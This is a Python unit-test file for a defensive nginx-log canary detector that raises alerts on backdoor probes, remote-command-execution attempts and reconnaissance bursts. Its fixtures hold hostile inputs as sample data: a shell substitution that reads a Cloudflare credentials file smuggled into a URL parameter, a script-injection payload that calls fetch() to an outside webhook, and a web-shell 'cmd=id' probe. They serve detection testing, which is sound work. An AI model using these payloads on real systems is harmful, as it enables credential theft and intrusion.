#!/usr/bin/env python3
"""Unit tests for infra/security/gittr-canary-watch.py."""

import importlib.util
import pathlib
import unittest

SCRIPT_PATH = pathlib.Path(__file__).with_name("gittr-canary-watch.py")
spec = importlib.util.spec_from_file_location("gittr_canary_watch", SCRIPT_PATH)
assert spec and spec.loader
mod = importlib.util.module_from_spec(spec)
import sys
sys.modules["gittr_canary_watch"] = mod
spec.loader.exec_module(mod)


def make_line(ip: str, target: str, status: int = 444, ua: str = "curl/8.5") -> str:
    return f'{ip} - - [01/Jan/2027:22:00:00 +0000] "GET {target} HTTP/1.1" {status} 0 "-" "{ua}"'


class CanaryWatchTests(unittest.TestCase):
    def test_backdoor_canary_triggers_immediately(self) -> None:
        det = mod.CanaryDetector()
        ev = mod.parse_nginx_line(make_line("203.0.113.10", "/__sh_abc123?cmd=id", status=404))
        self.assertIsNotNone(ev)
        alert, cap = det.inspect(ev, now=1000.0)
        self.assertFalse(cap)
        self.assertIsNotNone(alert)
        assert alert is not None
        self.assertEqual(alert.rule, "backdoor_canary")
        self.assertEqual(alert.severity, "CRITICAL")

    def test_api_rce_payload_triggers_immediately(self) -> None:
        det = mod.CanaryDetector()
        target = (
            "/api/git/repo-files?sourceUrl=https%3A%2F%2Fgithub.com%2Foctocat%2FHello-World"
            "%3Fx%3D%24%28cat+%2Froot%2F.secrets%2Fcloudflare.ini%29"
        )
        ev = mod.parse_nginx_line(make_line("203.0.113.11", target, status=400))
        alert, _ = det.inspect(ev, now=1000.0)
        self.assertIsNotNone(alert)
        assert alert is not None
        self.assertEqual(alert.rule, "api_rce_probe")

    def test_legacy_oauth_callback_phishing_click_is_ignored(self) -> None:
        det = mod.CanaryDetector()
        target = (
            "/api/github/callback?error=%3Cscript%3Efetch(%27https%3A%2F%2Fwebhook.site%2Fabc%27)%3C%2Fscript%3E"
        )
        ev = mod.parse_nginx_line(make_line("203.0.113.12", target, status=400, ua="Amethyst/1.22.2"))
        alert, _ = det.inspect(ev, now=1000.0)
        self.assertIsNone(alert)

    def test_single_dotenv_scan_is_silent_but_multi_bucket_burst_alerts(self) -> None:
        det = mod.CanaryDetector(burst_threshold=3, burst_window_secs=600)
        ip = "203.0.113.13"
        a1, _ = det.inspect(mod.parse_nginx_line(make_line(ip, "/.env")), now=1000.0)
        a2, _ = det.inspect(mod.parse_nginx_line(make_line(ip, "/.env.prod")), now=1005.0)  # same bucket
        a3, _ = det.inspect(mod.parse_nginx_line(make_line(ip, "/.git/config")), now=1010.0)
        self.assertIsNone(a1)
        self.assertIsNone(a2)
        self.assertIsNone(a3)
        a4, _ = det.inspect(mod.parse_nginx_line(make_line(ip, "/wp-login.php")), now=1020.0)
        self.assertIsNotNone(a4)
        assert a4 is not None
        self.assertEqual(a4.rule, "recon_burst")

    def test_cooldown_and_global_rate_cap(self) -> None:
        det = mod.CanaryDetector(ip_rule_cooldown_secs=3600, global_max_per_hour=2)
        # Same IP twice -> second suppressed
        a1, _ = det.inspect(mod.parse_nginx_line(make_line("203.0.113.1", "/__sh_1")), now=1000.0)
        a2, _ = det.inspect(mod.parse_nginx_line(make_line("203.0.113.1", "/__sh_2")), now=1005.0)
        self.assertIsNotNone(a1)
        self.assertIsNone(a2)
        # Second distinct IP -> allowed (hits cap=2)
        a3, cap3 = det.inspect(mod.parse_nginx_line(make_line("203.0.113.2", "/__sh_1")), now=1010.0)
        self.assertIsNotNone(a3)
        self.assertFalse(cap3)
        # Third distinct IP -> rate cap notice once, then silent
        a4, cap4 = det.inspect(mod.parse_nginx_line(make_line("203.0.113.3", "/__sh_1")), now=1020.0)
        self.assertIsNone(a4)
        self.assertTrue(cap4)
        a5, cap5 = det.inspect(mod.parse_nginx_line(make_line("203.0.113.4", "/__sh_1")), now=1030.0)
        self.assertIsNone(a5)
        self.assertFalse(cap5)

    def test_html_escaping_in_telegram_message(self) -> None:
        alert = mod.Alert(
            rule="api_rce_probe",
            severity="CRITICAL",
            ip="203.0.113.9",
            summary="test",
            target="/api/x?q=<b>$(id)</b>",
            status=400,
            ua="<script>x</script>",
            ts="01/Jan/2027:22:00:00 +0000",
        )
        msg = mod.format_telegram_html(alert)
        self.assertNotIn("<b>$(id)</b>", msg)
        self.assertIn("&lt;b&gt;$(id)&lt;/b&gt;", msg)
        self.assertNotIn("<script>x</script>", msg)


if __name__ == "__main__":
    unittest.main()
